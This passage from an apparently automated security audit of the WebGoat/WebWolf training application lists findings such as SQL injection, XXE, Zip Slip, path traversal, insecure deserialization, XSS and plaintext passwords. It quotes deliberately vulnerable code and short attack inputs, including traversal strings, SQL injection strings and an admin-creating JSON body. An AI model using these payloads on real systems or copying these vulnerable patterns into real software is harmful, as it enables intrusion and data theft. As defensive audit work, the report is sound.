            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: The endpoint returns all user accounts without any authorization check. Any caller that can reach the endpoint, or any authenticated non-admin user if global authentication is enforced, can enumerate all users and associated account data. This enables targeted attacks, user enumeration, and exposure of sensitive user information.

### [CRITICAL] Missing Authorization on User Creation Enables Privilege Escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java`:76
- **CWE**: CWE-862
- **Evidence**:
```
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: The handler persists an arbitrary `User` object supplied in the request body without verifying that the caller is authorized to create users, despite mapping to `access-control/users-admin-fix`. Because the application has admin users, as shown by the `isAdmin()` check in `usersFixed`, an attacker can submit a JSON body such as `{"username":"attacker","password":"...","admin":true}` to either path and create an administrative account. This is direct privilege escalation and can lead to full application compromise.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java



### [MEDIUM] Open Redirect via Unvalidated URL Parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
    @GetMapping("/OpenRedirect/realRedirect")
    public ModelAndView real(@RequestParam("url") String url) {
      // Intentionally vulnerable: no validation
      return new ModelAndView("redirect:" + url);
    }
```
- **Explanation**: The application accepts the `url` request parameter and uses it directly in a Spring MVC `redirect:` view without validating that it is a trusted, relative, or allow-listed destination. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com` and send it to a victim. When the victim clicks the link, the application performs a real HTTP redirect to the attacker-controlled site. This can be used for phishing, credential theft, malware delivery, or making malicious links appear to originate from the trusted application domain.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java



### [HIGH] Path traversal via unsanitized upload file name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22
- **Evidence**:
```
  public AttackResult uploadFileHandler(
      @RequestParam("uploadedFile") MultipartFile file,
      @RequestParam(value = "fullName", required = false) String fullName,
      @CurrentUsername String username) {
    return super.execute(file, fullName, username);
  }
```
- **Explanation**: The endpoint forwards the user-controlled `fullName` parameter, and the uploaded file name, directly to the file-write logic in `ProfileUploadBase.execute()` without validating or canonicalizing the path. An attacker can include `../` sequences in `fullName` to write the uploaded file outside the intended per-user upload directory, overwriting files such as another user’s profile picture or other application files. This can lead to data integrity loss, denial of service, or further compromise if attacker-controlled content is written to a sensitive or executable location.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java



### [CRITICAL] Path Traversal Leading to Arbitrary File Write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
        var uploadedFile = new File(uploadDirectory, fullName);
        uploadedFile.createNewFile();
        FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used directly to construct the destination file path without validating or sanitizing path separators. If an attacker supplies values such as `../../etc/cron.d/malicious`, `../webapps/ROOT/shell.jsp`, or an absolute path, the `File` object resolves outside the intended `uploadDirectory`. The file content from the uploaded multipart file is written before any path containment check (`attemptWasMade`) is performed. This allows an attacker to create or overwrite arbitrary files on the server with attacker-controlled content, potentially leading to remote code execution, privilege escalation, or persistent compromise.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java



### [HIGH] Relative Path Traversal via Insufficient "../" Sanitization
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
    return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The `fullName` value is sanitized only by removing literal occurrences of `../` using `String.replace`. This is not recursive and can be bypassed. For example, the payload `....//` contains `../` at an offset; after replacement it becomes `../`. If `super.execute` uses `fullName` to construct the upload destination, an attacker can submit `....//evil.txt`, which is sanitized to `../evil.txt`, causing the uploaded file to be written outside the intended profile directory. This allows arbitrary file upload to attacker-controlled relative paths, potentially leading to file overwrite, corruption, or code execution depending on the application environment.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java



### [HIGH] Path Traversal via URL-Encoded `id` Parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java`:99
- **CWE**: CWE-22
- **Evidence**:
```
    var queryParams = request.getQueryString();
    if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
      return ResponseEntity.badRequest()
          .body("Illegal characters are not allowed in the query params");
    }
    try {
      var id = request.getParameter("id");
      var catPicture =
          new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

      if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
        return ResponseEntity.ok()
            .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
            .body(FileCopyUtils.copyToByteArray(catPicture));
      }
      if (catPicture.exists()) {
        return ResponseEntity.ok()
            .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
            .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
            .body(Base64.getEncoder().encode(FileCopyUtils.copyToByteArray(catPicture)));
      }
      return ResponseEntity.status(HttpStatus.NOT_FOUND)
          .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
          .body(
              StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
                  .getBytes());
```
- **Explanation**: The filter inspects the raw query string, but `request.getParameter("id")` returns a percent-decoded value. An attacker can bypass the `..` and `/` check by URL-encoding traversal sequences, e.g. `?id=%2e%2e%2fpath-traversal-secret`. The decoded `id` is then concatenated into a `File` path relative to `catPicturesDirectory`, allowing the resolved file to escape the intended directory. The endpoint returns the file bytes when the resolved name contains `path-traversal-secret.jpg`, and if the resolved file does not exist it returns `catPicture.getParentFile().listFiles()`, which can disclose directory listings for directories reached through traversal. This allows unauthorized file disclosure and directory enumeration.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java



### [CRITICAL] Zip Slip path traversal in archive extraction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
ZipFile zip = new ZipFile(uploadedZipFile.toFile());
Enumeration<? extends ZipEntry> entries = zip.entries();
while (entries.hasMoreElements()) {
  ZipEntry e = entries.nextElement();
  File f = new File(tmpZipDirectory.toFile(), e.getName());
  InputStream is = zip.getInputStream(e);
  Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
}
```
- **Explanation**: The application extracts ZIP entries without validating or canonicalizing `ZipEntry.getName()`. An attacker can upload a ZIP archive containing entries such as `../../../path/to/target/file` or `../profile.png`. Because `new File(tmpZipDirectory.toFile(), e.getName())` resolves these relative paths outside the intended temporary directory, `Files.copy(..., REPLACE_EXISTING)` can write or overwrite arbitrary files accessible to the application. This can lead to remote code execution, application takeover, or persistent compromise depending on which files can be overwritten.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java



### [HIGH] Authentication Bypass via Spoofed Authentication Cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:95`
- **CWE**: CWE-287
- **Evidence**:
```
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: When the `spoof_auth` cookie is present, the application trusts the decoded cookie value as the authenticated identity and returns success for `tom` without requiring credentials. An attacker can craft a cookie value that decodes to `tom` and bypass the login flow, gaining unauthorized access as that user.

### [MEDIUM] Hardcoded Plaintext Credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Valid user credentials are embedded directly in the source code in plaintext. If the source code, compiled artifact, or repository is exposed, an attacker can use these credentials to authenticate as known users such as `admin`.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java



### [HIGH] Forgeable cookie value due to reversible encoding without integrity protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-345
- **Evidence**:
```
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    if (encodedValue == null) {
      return null;
    }

    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The encoding scheme is only reversible obfuscation: lowercase the value, append a fixed-length suffix, reverse the string, hex-encode, and base64-encode. It provides no cryptographic integrity, authentication, or signature. An attacker can decode any produced value and forge a valid-looking encoded cookie for arbitrary data by appending any 10-character suffix and applying the same transformations. Because `decode()` only strips the suffix by length and never verifies its value, forged suffixes are accepted. This enables cookie spoofing and can lead to session manipulation or privilege escalation when the encoded value is used as a security-sensitive cookie.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java



### [CRITICAL] SQL Injection via String Concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
        query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

        return executeSqlInjection(connection, query, usedUnion);
```
- **Explanation**: The `userid_6a` request parameter is copied into `accountName` and concatenated directly into a SQL query, which is then executed with `Statement.executeQuery(query)`. An attacker can close the string literal and append SQL syntax, such as `' OR '1'='1` or a `UNION SELECT` payload, to alter the query logic. This allows reading arbitrary database data, including user credentials, bypassing intended query constraints, and potentially modifying data depending on database privileges. The `unionQueryChecker` regex does not sanitize or parameterize the input and therefore does not prevent SQL injection.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java



### [CRITICAL] SQL Injection via User-Controlled Query String
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
      StringBuilder output = new StringBuilder();
      String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";

      try (Connection connection = dataSource.getConnection()) {
        try {
          Statement statement =
              connection.createStatement(
                  ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
          ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is passed directly into `injectableQueryAvailability()` and concatenated into the SQL query without parameterization or sanitization. An attacker can inject SQL syntax into `action_string` to alter the `WHERE` clause, use `UNION` or subqueries to exfiltrate database data, bypass intended filtering, and, depending on the JDBC driver/database configuration, potentially execute destructive statements. This results in compromise of confidentiality, integrity, and availability of the database.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java



### [CRITICAL] SQL Injection via unsanitized request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
    protected AttackResult injectableQuery(String login_count, String accountName) {
      String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
      try (Connection connection = dataSource.getConnection()) {
        PreparedStatement query =
            connection.prepareStatement(
                queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
```
- **Explanation**: The `accountName` request parameter is concatenated directly into the SQL query string before it is passed to `PreparedStatement`. Only `login_count` is bound as a parameter. An attacker can submit crafted values such as `1 OR 1=1`, `1 UNION SELECT ...`, or `' OR '1'='1` to alter the SQL semantics. This can allow authentication bypass, unauthorized disclosure of `user_data`, and potentially data modification or further database access depending on the database privileges and driver capabilities.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java



### [CRITICAL] SQL Injection via String Concatenation in SQL Query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:49
- **CWE**: CWE-89
- **Evidence**:
```
    String query =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";

    try (Connection connection = dataSource.getConnection()) {
      try {
        Statement statement =
            connection.createStatement(
                ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_UPDATABLE);
        log(connection, query);
        ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed with a `Statement`. An attacker can inject SQL syntax through either parameter to alter the query logic, bypass the `auth_tan` check, retrieve additional employee records, or use techniques such as `UNION` queries to extract other database data. Because the query is executed with the application’s database privileges, this can lead to full confidentiality exposure of the database and, depending on database permissions and driver behavior, additional impact.

### [HIGH] Cross-Site Scripting via Unescaped Database Output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:118
- **CWE**: CWE-79
- **Evidence**:
```
        while (results.next()) {
          table.append("<tr>");
          for (int i = 1; i < (numColumns + 1); i++) {
            table.append("<td>" + results.getString(i) + "</td>");
          }
          table.append("</tr>");
```
- **Explanation**: The `generateTable()` method builds HTML table cells by concatenating raw values from the `ResultSet` without HTML encoding. Because the query is vulnerable to SQL injection, an attacker can craft a result set containing attacker-controlled values, for example via a `UNION SELECT` payload returning `<script>` tags. Those values are then returned in the `AttackResult` output and rendered as HTML, allowing reflected XSS in the victim’s browser, which can be used to steal session cookies, perform actions as the victim, or deface the application.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java



### [CRITICAL] SQL Injection via Unsanitized Request Parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
    String queryInjection =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";
    try (Connection connection = dataSource.getConnection()) {
      // V2019_09_26_7__employees.sql
      int oldMaxSalary = this.getMaxSalary(connection);
      int oldSumSalariesOfOtherEmployees = this.getSumSalariesOfOtherEmployees(connection);
      // begin transaction
      connection.setAutoCommit(false);
      // do injectable query
      Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
      SqlInjectionLesson8.log(connection, queryInjection);
      statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL string and executed without parameterization, escaping, or validation. An attacker can close the SQL string literals and inject arbitrary SQL, for example by supplying payloads that alter the `WHERE` clause, use `UNION` to exfiltrate data, or execute additional statements if supported by the database. This allows unauthorized data access, data manipulation, and potential compromise of the underlying database depending on the privileges of the database user.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java



### [CRITICAL] Insecure Deserialization via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
    XStream xstream = new XStream();
    xstream.setClassLoader(Contact.class.getClassLoader());
    xstream.alias("contact", ContactImpl.class);
    xstream.ignoreUnknownElements();
    Contact contact = null;

    try {
      if (!StringUtils.isEmpty(payload)) {
        payload =
            payload
                .replace("+", "")
                .replace("\r", "")
                .replace("\n", "")
                .replace("> ", ">")
                .replace(" <", "<");
      }
      contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The endpoint accepts an attacker-controlled `payload` and passes it directly to `XStream.fromXML()` without restricting allowed classes or enabling XStream’s security framework. XStream can instantiate arbitrary classes from the classloader and reconstruct object graphs, allowing an attacker to supply malicious XML that triggers known gadget chains or unsafe constructors/setters. The minimal string replacements are not a security control and do not prevent XML deserialization attacks. Successful exploitation can lead to remote code execution, arbitrary file access, server-side request forgery, or other high-impact compromise.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java



### [HIGH] Reflected XSS via unencoded user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: The `field1` request parameter is concatenated directly into an HTML string and returned as the assignment `output` without HTML-entity encoding or context-aware escaping. The regex check is only used to determine success/failure and does not sanitize the input; even non-matching payloads are reflected in the failed response. An attacker can supply HTML/JavaScript in `field1` and cause script execution in a victim’s browser when the application renders the output, enabling session theft, credential phishing, or actions performed as the victim.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java



### [CRITICAL] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts the raw HTTP request body as `commentStr` and passes it directly to an XML parser. The surrounding logic shows that parsed XML content, including potentially expanded entity text, is processed (`comment.getText()` is compared against the secret file contents). An attacker can submit a crafted XML document with a DOCTYPE and external entity, such as an entity referencing `file:///.../secret.txt` or an external URL, causing the server to read local files or perform server-side requests. This can lead to disclosure of the per-user secret file and potentially arbitrary file read or SSRF.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java



### [HIGH] XML External Entity Injection via Insecure XMLInputFactory Configuration
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:71`
- **CWE**: CWE-611
- **Evidence**:
```
    protected Comment parseXml(String xml, boolean securityEnabled)
        throws XMLStreamException, JAXBException {
      var jc = JAXBContext.newInstance(Comment.class);
      var xif = XMLInputFactory.newInstance();

      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }

      var xsr = xif.createXMLStreamReader(new StringReader(xml));

      var unmarshaller = jc.createUnmarshaller();
      return (Comment) unmarshaller.unmarshal(xsr);
    }
```
- **Explanation**: The method parses attacker-supplied XML with `XMLInputFactory` using default settings unless `securityEnabled` is true. When `securityEnabled` is false, external entities/DTD processing are not disabled, allowing an attacker to submit XML containing a malicious `DOCTYPE` with external entity references. This can lead to local file disclosure, server-side request forgery, and denial of service via entity expansion. Even when `securityEnabled` is true, the hardening is incomplete because it does not explicitly disable DTD processing or external entity expansion, leaving parser-dependent residual risk.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java



### [HIGH] XML External Entity Processing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
      if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
        try {
          Comment comment = comments.parseXml(commentStr, false);
          comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint parses attacker-controlled XML from the request body through `comments.parseXml(commentStr, false)`. The `false` argument disables external-entity protections, allowing the parser to process DOCTYPE/entity declarations. An attacker can submit XML containing an external entity reference to read local files, access internal network resources via SSRF, or cause denial of service through entity expansion. The parsed entity content can be stored as a comment and potentially returned to the attacker.

### [LOW] Information Exposure Through Stack Trace
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:67`
- **CWE**: CWE-209
- **Evidence**:
```
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: When XML parsing fails, the application captures the full exception stack trace and returns it to the client. An attacker can trigger parsing errors with malformed or malicious XML to receive detailed internal information, such as class names, package structure, library versions, file paths, or parser internals. This can assist further attacks and expose sensitive implementation details.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java



### [CRITICAL] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
    public AttackResult createNewComment(
        @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
      String error = "";
      try {
        var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML from the request body and passes it directly to an XML parser without any visible safe-parser configuration. In this lesson, external entity resolution is enabled, so an attacker can submit XML containing external entity declarations to read local files (e.g., `/etc/passwd`, application secrets) or trigger server-side requests to internal URLs. The expanded entity content can be reflected or exfiltrated, leading to sensitive data disclosure, SSRF, and potential denial of service.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java



### [HIGH] Path Traversal in Uploaded File Destination
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
      var destinationDir = new File(fileLocation, username);
      destinationDir.mkdirs();
      // DO NOT use multipartFile.transferTo(), see
      // https://stackoverflow.com/questions/60336929/java-nio-file-nosuchfileexception-when-file-transferto-is-called
      try (InputStream is = multipartFile.getInputStream()) {
        var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
        Files.deleteIfExists(destinationFile);
        Files.copy(is, destinationFile);
      }
```
- **Explanation**: The code uses the attacker-supplied multipart filename directly in `Path.resolve()` without sanitization or normalization. If the filename contains traversal sequences such as `../../../../tmp/evil` or an absolute path such as `/tmp/evil`, `resolve()` can produce a path outside the intended `fileLocation/username` directory. `Files.deleteIfExists()` can then delete arbitrary files, and `Files.copy()` can write arbitrary files to locations controlled by the attacker. This can lead to remote code execution, configuration overwrite, webshell placement, or denial of service depending on the privileges of the application process.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java



### [HIGH] Missing Authorization on File Server Resource Handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-862
- **Evidence**:
```
      registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: Spring MVC interceptors registered through `addInterceptors()` are not applied to `ResourceHandlerRegistry` resource handler mappings. Therefore the `/files/**` endpoint, which serves files directly from the configured `fileLocation`, bypasses the `UserInterceptor` authentication/authorization control. If no external security filter explicitly protects `/files/**`, an unauthenticated attacker can request files from the file server directory and read uploaded or otherwise sensitive files. If `fileLocation` is broad or empty, this can expose arbitrary files from the server filesystem.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java



### [HIGH] CSRF Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java`:47
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled globally while the application uses cookie-based session authentication (`formLogin`, logout with session invalidation, and a session cookie). An attacker can trick an authenticated user into issuing state-changing requests to endpoints that are only protected by `anyRequest().authenticated()`, causing actions to be performed without the user's consent.

### [HIGH] Plaintext Password Storage / Weak Password Encoding
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java`:85
- **CWE**: CWE-256
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` causes Spring Security to compare passwords without hashing or salting. This means user passwords are effectively stored and processed in plaintext. If the user database, backups, logs, or application memory are exposed, all credentials are immediately usable.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java



### [HIGH] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256
- **Evidence**:
```
  public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
  }
```
- **Explanation**: The `addUser` method persists the supplied password directly through the repository without applying any hashing or secure password encoding. If the database, backups, or application logs are exposed, an attacker can obtain usable plaintext credentials. This can lead to direct account takeover and credential reuse against other systems.

## src/main/resources/application-webgoat.properties



### [HIGH] Exposed Spring Boot Actuator endpoints disclose sensitive configuration
- **File**: `src/main/resources/application-webgoat.properties`:82
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: If the Actuator endpoints are reachable and not protected by authentication/authorization, an attacker can request `/actuator/env` and `/actuator/configprops` to retrieve resolved application properties, including environment variables, database locations, OAuth client secrets, and other configuration values. The related `management.endpoint.health.show-details=always` setting can additionally leak internal component health details. This can enable further attacks or direct credential theft.

### [MEDIUM] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties`:14
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: If TLS is enabled but `WEBGOAT_KEYSTORE_PASSWORD` is not supplied, the application uses the hardcoded fallback password `password`. An attacker who can access or copy the packaged keystore can use this known password to extract the private key, decrypt TLS traffic, or impersonate the service.

### [MEDIUM] TLS disabled by default and application URL advertised over HTTP
- **File**: `src/main/resources/application-webgoat.properties`:16
- **CWE**: CWE-319
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is disabled by default, while the application advertises an HTTP URL. If the application is deployed on a non-loopback interface, such as Docker binding to `0.0.0.0`, all traffic including cookies, credentials, and lesson data may be transmitted in cleartext, allowing network attackers to intercept or modify sessions.

### [LOW] Stack traces enabled in HTTP error responses
- **File**: `src/main/resources/application-webgoat.properties`:1
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Error responses always include stack traces. An attacker can trigger application errors to reveal internal file paths, class names, dependency versions, and potentially sensitive data fragments from exception messages, assisting further exploitation.

## src/main/resources/lessons/jwt/js/jwt-refresh.js



### [HIGH] Hardcoded Credentials in Client-Side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
        data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `Jerry` user is embedded directly in client-side JavaScript and is therefore visible to any user who loads the page or inspects the browser source/network traffic. An attacker can extract this credential and use it to authenticate as the user against the `JWT/refresh/login` endpoint, leading to unauthorized access to any functionality available to that account.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js



### [HIGH] DOM XSS via unescaped HTML insertion in feedback and output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171`
- **CWE**: CWE-79
- **Evidence**:
```
              renderFeedback: function (feedback) {
                  var s = this.removeSlashesFromJSON(feedback);
                  this.$curFeedback.html(polyglot.t(s) || "");
                  this.$curFeedback.show(400)

              },

              renderOutput: function (output) {
                  var s = this.removeSlashesFromJSON(output);
                  this.$curOutput.html(polyglot.t(s) || "");
                  this.$curOutput.show(400)
              },
```
- **Explanation**: `onSuccessResponse` passes `data.feedback` and `data.output` from the AJAX response directly to these functions. They call `removeSlashesFromJSON` (which only strips backslashes) and then insert the result into the DOM with jQuery `.html()` after `polyglot.t()`, which does not HTML-encode the string. If an attacker can influence the server response (for example, reflected user input in lesson feedback/output or a 403 response rendered by `onErrorResponse`), arbitrary HTML/JavaScript executes in the victim's browser, enabling session/token theft, CSRF token disclosure, or performing actions as the victim.
